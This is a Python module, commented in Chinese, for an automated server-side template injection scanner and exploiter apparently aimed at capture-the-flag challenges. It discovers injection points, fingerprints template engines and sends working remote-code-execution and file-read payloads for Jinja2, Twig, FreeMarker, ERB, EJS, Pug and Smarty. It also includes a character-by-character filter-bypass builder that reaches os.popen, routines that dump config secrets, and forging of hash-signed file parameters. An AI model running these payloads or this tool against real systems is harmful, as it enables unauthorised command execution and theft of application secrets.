# -*- coding: utf-8 -*-
"""模块七: 服务端模板注入 (SstiScanner)。

注入点自动识别(GET 参数/表单) → 五种语法双标记确认({{}}/${}/<%= %>/#{}/{}) →
引擎族指纹(字符串重复区分 python 系/twig) → 族特异模板直读/RCE 读 flag →
泄露 secret 与提示路径后 hash 参数伪造多轮跟读 → flag。

设计要点(泛化, 不过拟合单题):
  - 确认用两枚不相交标记(9999*9999 / 8888*8888)同请求双命中, 排除页噪碰巧
  - 引擎族只分"语法族 + 是否字符串重复", 利用按族铺开多引擎载荷, 不赌单一引擎
  - hash 伪造是通用模式: 文件参数 + 摘要参数同 URL 时, 试 md5/sha1/sha256
    (secret+文件名 / 文件名+secret) 六种组合; 挖到新路径再来一轮(提示页两级链)
"""

from __future__ import annotations

import hashlib
import html as html_mod
import re
import threading
from concurrent.futures import ThreadPoolExecutor
from typing import Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urljoin, urlparse

import requests

from ..ctx import Ctx
from ..events import Verdict, point_match
from ..flags import find_flags
from ..htmlparse import Form, discover_params_all, parse_forms
from ..http import make_query
from ..sourceutils import payload_echoed
from ..wordlists import SSTI_PAGES, SSTI_PARAMS

MARK_A = "99980001"        # 9999*9999
MARK_B = "79012344"        # 8888*8888
MARK_REPEAT = "AAAAAAA"    # 'A'*7: python 系字符串重复; twig 数值乘为 0

# 受限字符集探测: WAF 拦 * + ' ` 等时算式类探测全灭, 纯数字字面量仍可渲染
SIMPLE_MARK_A = "7777777"
SIMPLE_MARK_B = "8888888"
SIMPLE_DETECT = [
    ("pycurly", "{{7777777}}{{8888888}}"),
    ("dollar", "${7777777}${8888888}"),
    ("erb", "<%= 7777777 %><%= 8888888 %>"),
    ("hash", "#{7777777}#{8888888}"),
    ("smarty", "{7777777}{8888888}"),
]

# 受限字符集利用池: 纯标识符/点号表达式(无引号/星号/括号/空格),
# WAF 拦特殊字符时唯一能执行的 dump 类载荷; secret 泄露后接 hash 伪造链拿 flag
RESTRICTED_PAYLOADS = [
    ("rx-handler-settings", "{{handler.settings}}"),
    ("rx-handler-app", "{{handler.application}}"),
    ("rx-app-settings", "{{handler.application.settings}}"),
    ("rx-config", "{{config}}"),
    ("rx-settings", "{{settings}}"),
    ("rx-request", "{{request}}"),
    ("rx-self", "{{self}}"),
    ("rx-paren-free-config", "{{url_for.__globals__['current_app'].config}}"),
    ("rx-paren-free-config2", "{{get_flashed_messages.__globals__['current_app'].config}}"),
    ("rx-cycler-globals", "{{cycler.__init__.__globals__}}"),
    ("rx-lipsum-globals", "{{lipsum.__globals__}}"),
    ("rx-namespace-globals", "{{namespace.__init__.__globals__}}"),
    ("rx-urlfor-globals", "{{url_for.__globals__}}"),
    ("rx-dict-globals", "{{dict.__init__.__globals__}}"),
    ("rx-dollar-data", "${.data_model}"),
]

# (语法族, 双标记探测载荷) 两枚独立算式同请求输出, 命中其一不算
DETECT = [
    ("pycurly", "{{9999*9999}}{{8888*8888}}"),
    ("dollar", "${9999*9999}${8888*8888}"),
    ("erb", "<%= 9999*9999 %><%= 8888*8888 %>"),
    ("hash", "#{9999*9999}#{8888*8888}"),
    ("smarty", "{9999*9999}{8888*8888}"),
    ("smarty", '{math equation="9999*9999"}{math equation="8888*8888"}'),
]

REPEAT_PROBE = "{{'A'*7}}"        # python 系模板
REPEAT_PROBE_DOLLAR = "${'A'*7}"
REPEAT_PROBE_ERB = "<%= 'A'*7 %>" # ERB 是 Ruby: 'A'*7 同样重复

# 无括号 config 泄露链: 括号被剥/禁的 WAF 下唯一可达的 app 配置面;
# config/self 被模板 set None 也拦不住(current_app.__globals__ 侧门)
PAREN_FREE_CONFIG = [
    "{{url_for.__globals__['current_app'].config}}",
    "{{get_flashed_messages.__globals__['current_app'].config}}",
    "{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__globals__['current_app'].config}}",
]

# ── 受限字符集逐字符逃逸(无引号/无下划线/无方括号/无空格 + 词黑名单) ──
# 原语: (dict(a=1)|join|center(3)|urlencode|first~dict(c=1)|join) 求值为 "%c";
#   dict|join 出字母 c, center 造空格, urlencode 把空格变 %20, first 取 %
# 任意字符 = "%c" % <ord>; 任意串 = 逐字符 ~ 拼接 → 敏感词零出现。
# 链: lipsum.__globals__.get("os").popen(cmd).read()
PC_FMT = "(dict(a=1)|join|center(3)|urlencode|first~dict(c=1)|join)"
CHARSET_ESCAPE_CMDS = ["env", "cat</flag", "cat</f*", "cat</flag.txt", "ls</"]


def charwise(word: str) -> str:
    """受限字符集下逐字符构造任意字符串的表达式。

    输出仅含字母数字与 ( ) | ~ % , —— 无引号/下划线/方括号/空格,
    且不出现在意单词原文(每字符走 %c 序数), 词黑名单对其免疫。
    """
    return "~".join(f"({PC_FMT})%{ord(ch)}" for ch in word)


def charset_escape_payload(cmd: str) -> str:
    """lipsum.__globals__ → .get("os") → .popen(cmd)() → .read() 全逐字符版。"""
    return ("{{((lipsum|attr(" + charwise("__globals__") + "))|attr(" +
            charwise("get") + ")(" + charwise("os") + "))|attr(" +
            charwise("popen") + ")(" + charwise(cmd) + ")|attr(" +
            charwise("read") + ")()}}")


def charset_escape_probe() -> str:
    """原语验证载荷: 渲染出 _pc9x_ 标记(带下划线, 页噪不撞)说明 %c 构造可用。"""
    return "{{" + charwise("_pc9x_") + "}}"

# 族特异利用池: (标签, 载荷)。同族覆盖多引擎, 命中哪个算哪个。
PY_PAYLOADS = [
    ("py-settings", "{{handler.settings}}"),
    ("py-config", "{{config}}"),
    ("py-config-items", "{{config.items()}}"),
    ("py-paren-free-config", "{{url_for.__globals__['current_app'].config}}"),
    ("py-paren-free-config2", "{{get_flashed_messages.__globals__['current_app'].config}}"),
    ("py-popen-cycler", "{{cycler.__init__.__globals__.os.popen('cat /flag /flag.txt flag flag.txt 2>/dev/null').read()}}"),
    ("py-popen-lipsum", "{{lipsum.__globals__['os'].popen('cat /flag /flag.txt flag flag.txt 2>/dev/null').read()}}"),
    ("py-popen-import", "{{__import__('os').popen('cat /flag /flag.txt flag flag.txt 2>/dev/null').read()}}"),
    ("py-popen-self", "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat /flag /flag.txt flag flag.txt 2>/dev/null').read()}}"),
    ("py-globals-dump", "{{cycler.__init__.__globals__}}"),
    ("py-mro-dump", "{{''.__class__.__mro__[1].__subclasses__()}}"),
    ("py-file-read", "{{open('/flag').read()}}"),
]
TWIG_PAYLOADS = [
    ("twig-include", "{{include('/flag')}}"),
    ("twig-filter-read", "{{['/flag']|filter('file_get_contents')}}"),
    ("twig-filter-cmd", "{{['cat /flag']|filter('system')}}"),
    ("twig-rce", "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag')}}"),
    ("twig-dump", "{{dump()}}"),
    ("twig-app-dump", "{{app.request.server.all|json_encode}}"),
]
DOLLAR_PAYLOADS = [
    ("fm-execute", "${\"freemarker.template.utility.Execute\"?new()(\"cat /flag\")}"),
    ("mako-popen", "${__import__('os').popen('cat /flag /flag.txt flag flag.txt 2>/dev/null').read()}"),
    ("groovy-exec", "${''.class.forName('java.lang.Runtime').getRuntime().exec('cat /flag')}"),
    ("fm-file", "${\"freemarker.template.utility.ObjectConstructor\"?new()(\"java.io.FileInputStream\",\"/flag\").read()}"),
]
ERB_PAYLOADS = [
    ("erb-read", "<%= File.read('/flag') %>"),
    ("erb-cmd", "<%= `cat /flag` %>"),
    ("erb-system", "<%= system('cat /flag') %>"),
    ("ejs-cmd", "<%= process.mainModule.require('child_process').execSync('cat /flag') %>"),
]
HASH_PAYLOADS = [
    ("thymeleaf-read", "${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/flag'))}"),
    ("pug-cmd", "#{process.mainModule.require('child_process').execSync('cat /flag')}"),
]
SMARTY_PAYLOADS = [
    ("smarty-php", "{php}echo file_get_contents('/flag');{/php}"),
    ("smarty-cmd", "{system('cat /flag')}"),
    ("smarty-read", "{file_get_contents('/flag')}"),
]
FAMILY_PAYLOADS = {
    "pycurly": PY_PAYLOADS,
    "twig": TWIG_PAYLOADS,
    "dollar": DOLLAR_PAYLOADS,
    "erb": ERB_PAYLOADS,
    "hash": HASH_PAYLOADS,
    "smarty": SMARTY_PAYLOADS,
}

# secret 挖掘(模板 dump 输出里找可用于 hash 伪造的密钥)
SECRET_PATS = [
    re.compile(r"""['"]?(?:cookie_)?(?:secret|key|salt|token|sign)['"]?\s*[:=]\s*['"]([^'"]{6,128})['"]""", re.I),
    re.compile(r"""['"]([A-Fa-f0-9]{16,64})['"]"""),
    re.compile(r"""['"]([A-Za-z0-9+/=_\-]{24,128})['"]"""),
]
# 提示页/响应里挖路径线索(两级跟读链)。不能只认 "flag" 字面量:
# CTF 惯用怪名提示路径(如 /fllllllllllllaaaaagggggg)不含 flag 子串。
PATH_PAT = re.compile(r"/[A-Za-z0-9_.\-/]{2,80}")
SYS_FIRST = {"etc", "usr", "bin", "sbin", "lib", "lib64", "proc", "sys", "dev",
             "var", "opt", "run", "boot", "media", "mnt", "srv", "tmp", "root",
             "home", "html", "static", "assets", "css", "js", "img", "images"}
NOISE_DIRS = {"flag_policy", "flag-format", "flag_format"}

HASH_PARAMS = ("filehash", "hash", "md5", "sha1", "sign", "signature", "token", "checksum", "auth")
FILE_PARAMS = ("file", "filename", "path", "page", "name", "template", "tpl", "doc", "view")
DEFAULT_FILE_CANDIDATES = ["/flag", "/flag.txt", "flag", "flag.txt",
                           "/home/ctf/flag", "/var/www/html/flag.php"]

MAX_FORGE_ROUNDS = 2
MAX_FORGE_REQS = 96


def mine_secrets(text: str) -> List[str]:
    """从模板 dump/页面文本挖候选 secret(保序去重)。

    先反转义: 模板 autoescape 会把 dump 里的引号喷成 &#39;, 直接匹配全落空。"""
    text = html_mod.unescape(text or "")
    out: List[str] = []
    for pat in SECRET_PATS:
        for m in pat.finditer(text):
            v = m.group(1)
            if v in out or v in MARK_REPEAT or v.isdigit():
                continue
            out.append(v)
    return out[:12]


def mine_paths(text: str) -> List[str]:
    """挖绝对路径线索(提示页"flag in /xxx"两级链用)。

    含 flag 的路径优先; 系统目录下的短名(如 /etc/passwd)不作跟读目标,
    但 /flag 这类根目录 flag 名保留。"""
    text = html_mod.unescape(text or "")
    out: List[str] = []
    for m in PATH_PAT.finditer(text):
        p = m.group(0).rstrip(".,;:)") or m.group(0)
        if p in out or p.lower() in NOISE_DIRS or len(p) < 3:
            continue
        first = p.lstrip("/").split("/", 1)[0].lower()
        base = p.rsplit("/", 1)[-1]
        if first in SYS_FIRST and "flag" not in p.lower():
            continue
        if first in SYS_FIRST and base.lower() in ("passwd", "shadow", "hosts"):
            continue
        out.append(p)
    # 含 flag 的路径排前(更可能是提示目标)
    out.sort(key=lambda s: ("flag" not in s.lower(), len(s)))
    return out[:12]


_DIGESTS = ("md5", "sha1", "sha256")


def _hx(algo: str, s: str) -> str:
    return hashlib.new(algo, s.encode()).hexdigest()


def forge_hashes(secret: str, fname: str, rule: str = "") -> List[Tuple[str, str]]:
    """校验构造枚举: (构造名, 摘要)。

    覆盖常见 filehash/token 校验形态(扁平拼接与嵌套摘要, s=secret, f=文件名):
      H(s+f) H(f+s) H(f)
      H(s+H(f)) H(H(f)+s) H(H(f))      ← md5(secret+md5(filename)) 型
      H(H(s)+f) H(f+H(s))
    外层×内层各 md5/sha1/sha256(hex)。rule 非空时只保留该构造名
    (规则反推命中后按单一规则伪造, 省请求)。"""
    out: List[Tuple[str, str]] = []
    for a in _DIGESTS:
        forms: List[Tuple[str, str]] = []
        if secret:
            forms += [(f"{a}(s+f)", secret + fname),
                      (f"{a}(f+s)", fname + secret)]
        forms.append((f"{a}(f)", fname))
        for b in _DIGESTS:
            inner_f = _hx(b, fname)
            if secret:
                forms += [(f"{a}(s+{b}(f))", secret + inner_f),
                          (f"{a}({b}(f)+s)", inner_f + secret)]
            forms.append((f"{a}({b}(f))", inner_f))
            if secret:
                inner_s = _hx(b, secret)
                forms += [(f"{a}({b}(s)+f)", inner_s + fname),
                          (f"{a}(f+{b}(s))", fname + inner_s)]
        for lab, material in forms:
            if rule and lab != rule:
                continue
            out.append((lab, _hx(a, material)))
    return out


def calibrate_hash_rule(pairs: List[Tuple[str, str]],
                        secrets: List[str]) -> Optional[Tuple[str, str]]:
    """用已知合法 (文件名, 摘要) 对反推 (secret, 构造名)。

    带 filehash 的页面链接就是现成已知样本; 单对可能多构造撞车,
    以全部已知对取交集收窄。无可用样本返回 None(退回构造枚举)。"""
    if not pairs:
        return None
    for secret in [""] + [s for s in secrets if s]:
        labels: Optional[set] = None
        for fname, want in pairs:
            if not fname or not want:
                continue
            hit = {lab for lab, dig in forge_hashes(secret, fname) if dig == want}
            labels = hit if labels is None else labels & hit
            if not labels:
                break
        if labels:
            return secret, sorted(labels)[0]
    return None


class SstiScanner:
    name = "ssti"
    label = "模板注入"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self.injected = False
        self._secrets: List[str] = []
        self._paths: List[str] = []      # 挖到的路径线索(优先于默认候选)

    # ---------- 发现注入点 ----------
    def _discover(self) -> Tuple[List[Tuple[str, str, str]], List[Form]]:
        home = self.ctx.cached(self.cfg.url)
        html = home.text if home is not None else ""
        gets: List[Tuple[str, str, str]] = []
        seen = set()
        for name, sample in discover_params_all(html, self.cfg.url):
            q = urlparse(sample).query
            val = parse_qs(q, keep_blank_values=True).get(name, ["1"])[0]
            key = (name, sample)
            if key in seen:
                continue
            seen.add(key)
            gets.append((name, sample, val or "1"))
        for name in ("msg", "name", "content", "page", "template", "tpl", "view",
                     "input", "string", "text", "q", "search"):
            if not any(g[0] == name for g in gets):
                gets.append((name, self.cfg.url, "hello"))
        # 反射端点盲打: 注入点常藏在首页无链接的 /error 之类页面,
        # 只在首页 URL 上兜底参数永远探不到 → 按端点字典补点(限量防爆)
        blind = 0
        for page in SSTI_PAGES:
            for name in SSTI_PARAMS:
                if blind >= 24:
                    break
                u = self.cfg.url.rstrip("/") + page
                if any(g[1] == u and g[0] == name for g in gets):
                    continue
                gets.append((name, u, "hello"))
                blind += 1
        forms = parse_forms(html, self.cfg.url) if html else []
        return gets, forms

    def _send_get(self, sample: str, param: str, value: str) -> Optional[requests.Response]:
        try:
            return self.ctx.get(make_query(sample, param, value))
        except requests.RequestException:
            return None

    # ---------- 路径注入点 ----------
    ROUTE_RE = re.compile(
        r"""@(?:app|bp|blueprint)\.route\(\s*['"]([^'"]+)['"]""", re.I)

    def _route_templates(self) -> List[str]:
        """从源码语料挖带参数路由, 归一成 '{}' 占位模板。

        Flask: @app.route('/shrine/<path:shrine>') → /shrine/{}
        Express/FastAPI 风格 ':x' 段 → {} (单一功能: 路由参数位提取)。"""
        out: List[str] = []
        for _u, src in list(self.ctx.sources.items()):
            for m in self.ROUTE_RE.finditer(src or ""):
                r = m.group(1)
                if "<" not in r:
                    continue
                r = re.sub(r"<[^>]+>", "{}", r)
                if r not in out:
                    out.append(r)
        return out

    def _send_path(self, route_tmpl: str, value: str) -> Optional[requests.Response]:
        from urllib.parse import quote
        url = self.cfg.url.rstrip("/") + route_tmpl.format(
            quote(value or "hello", safe="'\".$_-*/ "))
        try:
            return self.ctx.get(url)
        except requests.RequestException:
            return None

    def _send_post(self, form: Form, field: str, value: str) -> Optional[requests.Response]:
        """按表单声明的 method 发送; 空字段填良性默认值(与 sqli._send_form 一致:
        很多后端对空参数直接早退, 漏带字段会让注入静默失败)。"""
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        data = {k: (v if v not in (None, "") else "1")
                for k, v in form.fields.items()}
        data[field] = value
        try:
            if (form.method or "GET").upper() == "GET":
                return self.ctx.get(action, params=data)
            return self.ctx.post(action, data=data)
        except requests.RequestException:
            return None

    # ---------- 探测 ----------
    def _detect_family(self, send: Callable[[str], Optional[requests.Response]],
                       base_value: str, where: str) -> Optional[Tuple[str, bool]]:
        """基线 + 双标记同请求探测 → (引擎族, 是否受限字符集); 未命中 None。
        probe()(轻量判定)与 _probe_point()(全流程)共用; 命中即上报 finding。"""
        baseline = send(base_value)
        if baseline is None:
            baseline = send(base_value)
        if baseline is None:
            self.log.detail(f"SSTI 跳过 {where}: 基线请求失败")
            return None
        base_text = baseline.text or ""
        self.ctx.feed(base_text, where)
        if MARK_A in base_text or MARK_B in base_text:
            return None                      # 页噪已含标记, 无法判别

        # 双标记同请求确认: 两枚都回显才算命中
        for fam, payload in DETECT:
            r = send(base_value + payload)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            if MARK_A in text and MARK_B in text and not payload_echoed(payload, text):
                self.injected = True
                self.log.ok(f"模板注入确认 [{fam}]: {where}")
                self.ctx.add_finding(
                    self.label, "inject",
                    f"模板注入确认 ({fam}): {where}", payload=base_value + payload)
                return (fam, False)

        # 受限字符集兜底: WAF 拦 *+'` 时算式类探测全灭, 纯数字字面量仍可渲染
        if SIMPLE_MARK_A in base_text or SIMPLE_MARK_B in base_text:
            return None
        for fam, payload in SIMPLE_DETECT:
            r = send(base_value + payload)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            if (SIMPLE_MARK_A in text and SIMPLE_MARK_B in text
                    and not payload_echoed(payload, text)):
                self.injected = True
                self.log.ok(f"模板注入确认(受限字符集) [{fam}]: {where}")
                self.ctx.add_finding(
                    self.label, "inject",
                    f"模板注入确认 (受限字符集, {fam}): {where}",
                    payload=base_value + payload)
                return (fam, True)
        return None

    def _probe_point(self, send: Callable[[str], Optional[requests.Response]],
                     base_value: str, where: str) -> None:
        if self.ctx.stopped:
            return
        hit = self._detect_family(send, base_value, where)
        if not hit:
            return
        hit_family, restricted = hit

        # 引擎族指纹: python 系字符串重复 'A'*7 = AAAAAAA; twig 数值乘不重复。
        # 受限字符集下重复算式同样被拦, 直接走受限利用池(纯标识符 dump)
        family = hit_family
        if restricted:
            family = "restricted"
        elif hit_family == "pycurly":
            r = send(base_value + REPEAT_PROBE)
            text = (r.text if r is not None else "") or ""
            if MARK_REPEAT in text:
                family = "pycurly"
            else:
                family = "twig"
        elif hit_family == "dollar":
            r = send(base_value + REPEAT_PROBE_DOLLAR)
            if r is not None and MARK_REPEAT in (r.text or ""):
                family = "dollar"
        self.log.detail(f"SSTI 引擎族: {family} @ {where}")

        self._exploit(send, base_value, where, family)

    # ---------- 利用 ----------
    def _exploit(self, send: Callable[[str], Optional[requests.Response]],
                 base_value: str, where: str, family: str) -> None:
        if family == "restricted":
            payloads = list(RESTRICTED_PAYLOADS)   # 纯标识符, 无特殊字符
        else:
            payloads = list(FAMILY_PAYLOADS.get(family, []))
            payloads += PY_PAYLOADS if family != "pycurly" else []
        for label, payload in payloads:
            if self.ctx.stopped:
                return
            r = send(base_value + payload)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"SSTI {label} {where}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f"模板注入提取 flag: {where}", payload=payload)
                return
            self._mine(text)

        # 泄露 secret → hash 参数伪造多轮跟读
        if self._secrets:
            self._hash_forge(where)

        # 受限字符集逐字符逃逸: 连纯标识符 dump(config/__globals__) 都被
        # 词黑名单拦时, 最后用 %c 序数构造全部名字/命令(词零出现)打 RCE
        if family == "restricted":
            self._charset_escape(send, base_value, where)

    def _charset_escape(self, send: Callable[[str], Optional[requests.Response]],
                        base_value: str, where: str) -> None:
        r = send(base_value + charset_escape_probe())
        if r is None or "_pc9x_" not in (r.text or ""):
            self.log.detail(f"受限字符集 %c 原语不可用: {where}")
            return
        self.log.ok(f"受限字符集 %c 逐字符构造可用: {where}")
        for cmd in CHARSET_ESCAPE_CMDS:
            if self.ctx.stopped:
                return
            payload = charset_escape_payload(cmd)
            r = send(base_value + payload)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"SSTI charset-escape {where}")
                self.ctx.add_finding(
                    self.label, "rce",
                    f"受限字符集逐字符逃逸 RCE: {where}", payload=cmd)
                return
            self._mine(text)

    def _mine(self, text: str) -> None:
        for s in mine_secrets(text):
            if s not in self._secrets:
                self._secrets.append(s)
                self.log.ok(f"SSTI 泄露 secret 候选: {s[:48]}")
                self.ctx.add_finding(
                    self.label, "secret",
                    f"模板泄露 secret 候选: {s[:48]}")
        for p in mine_paths(text):
            if p not in self._paths:
                self._paths.append(p)

    # ---------- hash 参数伪造 ----------
    def _forge_targets(self) -> List[Tuple[str, str, str, str, str]]:
        """从已见 URL 找 (URL, 文件参数名, 摘要参数名, 文件值, 摘要值)。

        摘要值是现成的"已知合法对": 页面链接里的 filehash 由作者算好,
        拿它反推校验构造(含嵌套摘要), 不必穷举。"""
        out: List[Tuple[str, str, str, str, str]] = []
        html = ""
        home = self.ctx.cached(self.cfg.url)
        if home is not None:
            html = home.text or ""
        seen = set()
        for name, sample in discover_params_all(html, self.cfg.url):
            q = parse_qs(urlparse(sample).query, keep_blank_values=True)
            fkey = next((k for k in q if k.lower() in FILE_PARAMS), None)
            hkey = next((k for k in q if k.lower() in HASH_PARAMS), None)
            if not fkey or not hkey:
                continue
            key = (sample, fkey, hkey)
            if key in seen:
                continue
            seen.add(key)
            out.append((sample, fkey, hkey,
                        q.get(fkey, [""])[0], q.get(hkey, [""])[0]))
        return out

    def _hash_forge(self, where: str) -> None:
        """原样跟读 → 已知对反推校验规则 → 按规则(或构造枚举)多轮伪造。"""
        targets = self._forge_targets()
        if not targets:
            return
        tried: set = set()
        n = 0
        # 0) 原样跟读: 页面自带的 hash 常是合法摘要(作者算好放链接里的),
        #    直接访问就能读提示文件, 不用伪造
        for sample, fkey, hkey, cur_f, cur_h in targets:
            if cur_f and cur_h:
                tried.add((sample, cur_f, hkey, cur_h))   # 原样读过, 伪造波次别再打
            if self.ctx.stopped:
                return
            try:
                r = self.ctx.get(sample)
            except requests.RequestException:
                continue
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"SSTI 原样链接读取 {where}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f"hash 链接原样可读 flag: {sample}: {where}")
                return
            self._mine(text)

        # 0.5) 规则反推: 已知 (文件名, 摘要) 对上构造表, 多对取交集定构造。
        #      嵌套摘要(md5(secret+md5(f)) 等)不必穷举, 直接锁定。
        known = [(f_, h_) for _, _, _, f_, h_ in targets if f_ and h_]
        rule = calibrate_hash_rule(known, self._secrets)
        if rule:
            r_secret, r_lab = rule
            self.log.ok(f"SSTI hash 校验规则反推命中: {r_lab}"
                        f" ({'带 secret' if r_secret else '无 secret'})")
            self.ctx.add_finding(
                self.label, "hash-rule",
                f"hash 校验规则反推命中: {r_lab}", payload=r_lab)

        # 分波轮转: 第 i 波里所有候选文件只打自己构造表的第 i 招,
        # 首选招式先全文件过一遍再进深招。否则单文件深枚举会把请求
        # 预算烧光后 return, 其余文件(含中途新挖到的提示路径)连
        # 首选招都没试过。
        for _round in range(MAX_FORGE_ROUNDS):
            candidates: List[str] = []
            for _, _, _, cur_f, _ in targets:
                for f in ([cur_f] if cur_f else []) + self._paths + DEFAULT_FILE_CANDIDATES:
                    if f and f not in candidates:
                        candidates.append(f)
            candidates = candidates[:10]
            secret_list = [rule[0]] if rule else [""] + self._secrets[:4]
            tables = [[forge_hashes(s, fname, rule[1] if rule else "")
                       for s in secret_list] for fname in candidates]
            depth = max((len(v) for tab in tables for v in tab), default=0)
            progress = False
            for i in range(depth):
                for ci, fname in enumerate(candidates):
                    for si, s in enumerate(secret_list):
                        vals = tables[ci][si]
                        if i >= len(vals):
                            continue
                        algo, digest = vals[i]
                        for sample, fkey, hkey, cur_f, cur_h in targets:
                            key = (sample, fname, hkey, digest)
                            if key in tried:
                                continue
                            tried.add(key)
                            if n >= MAX_FORGE_REQS or self.ctx.stopped:
                                return
                            u = make_query(make_query(sample, fkey, fname), hkey, digest)
                            try:
                                r = self.ctx.get(u)
                            except requests.RequestException:
                                continue
                            n += 1
                            if r is None:
                                continue
                            text = r.text or ""
                            self.ctx.feed(text, where)
                            found = find_flags(text, self.cfg.flag_policy)
                            if found:
                                for f in found:
                                    self.ctx.add_flag(f, f"SSTI hash 伪造 {algo} {fname} {where}")
                                self.ctx.add_finding(
                                    self.label, "flag",
                                    f"hash 参数伪造读取 flag: {fname} ({algo}): {where}",
                                    payload=f"{hkey}={digest}")
                                return
                            before = len(self._paths)
                            self._mine(text)
                            if len(self._paths) > before:
                                progress = True   # 挖到新路径 → 换波重建候选跟读
                if progress or self.ctx.stopped:
                    break
            if not progress or self.ctx.stopped:
                break
        if n:
            self.log.detail(f"hash 伪造 {n} 次未出 flag: {where}")

    # ---------- 主流程 ----------
    def _jobs(self) -> List[Tuple[Callable[[str], Optional[requests.Response]], str, str]]:
        gets, forms = self._discover()
        self.log.info(f"SSTI 注入点发现: GET {len(gets)} 个, 表单 {len(forms)} 个")

        jobs: List[Tuple[Callable[[str], Optional[requests.Response]], str, str]] = []
        for form in forms:
            for field_name in list(form.fields):
                jobs.append((
                    lambda v, f=form, fn=field_name: self._send_post(f, fn, v),
                    form.fields.get(field_name) or "hello",
                    f"{(form.method or 'GET').upper()} {form.action or form.page_url} 参数 {field_name}",
                ))
        for param, sample, base_value in gets:
            jobs.append((
                lambda v, p=param, s=sample: self._send_get(s, p, v),
                base_value,
                f"GET {sample} 参数 {param}",
            ))
        # 路径注入点: 源码路由参数(<path:x>)是模板执行位, 挂在 URL 路径里,
        # 查询参数面永远探不到(单一攻击点: 路由路径注入)
        for route in self._route_templates()[:6]:
            jobs.append((
                lambda v, r=route: self._send_path(r, v),
                "",
                f"PATH {self.cfg.url.rstrip('/')}{route.replace('{}', '<注入位>')}",
            ))
        return jobs

    def run(self) -> None:
        self.deep(None)

    def deep(self, points: Optional[List[str]] = None) -> None:
        jobs = self._jobs()
        if points:
            total = len(jobs)
            jobs = [j for j in jobs if point_match(points, j[2])]
            self.log.info(f"SSTI 定点过滤: 剩 {len(jobs)}/{total} 注入点")
        done = [0]
        lock = threading.Lock()

        def job(item) -> None:
            send, base_value, where = item
            try:
                if not self.ctx.stopped:
                    self._probe_point(send, base_value, where)
            except Exception as e:
                self.log.detail(f"SSTI 探测异常 {where}: {e}")
            finally:
                with lock:
                    done[0] += 1

        with ThreadPoolExecutor(max_workers=min(self.cfg.threads, 4)) as ex:
            list(ex.map(job, jobs))
        self.log.info(f"SSTI 探测完成: {done[0]}/{len(jobs)} 个点")

    def probe(self) -> List[Verdict]:
        """每注入点 ≤6 发(基线+双标记探测): 模板族判活。命中即共用的
        _detect_family 上报 finding; probe 不发利用载荷。"""
        jobs = self._jobs()
        out: List[Verdict] = []
        for send, base_value, where in jobs[:8]:
            if self.ctx.stopped or self.ctx.http.cancel_event.is_set():
                break
            hit = self._detect_family(send, base_value, where)
            fam, restricted = hit if hit else (None, False)
            out.append(Verdict(
                self.name, where,
                f"family:{fam}" if fam else "", bool(fam),
                "双标记同请求回显确认" if fam else "",
                ("受限字符集命中" if restricted else
                 ("probe 未命中; 族特异利用载荷仅 deep 覆盖" if not fam else ""))))
        return out
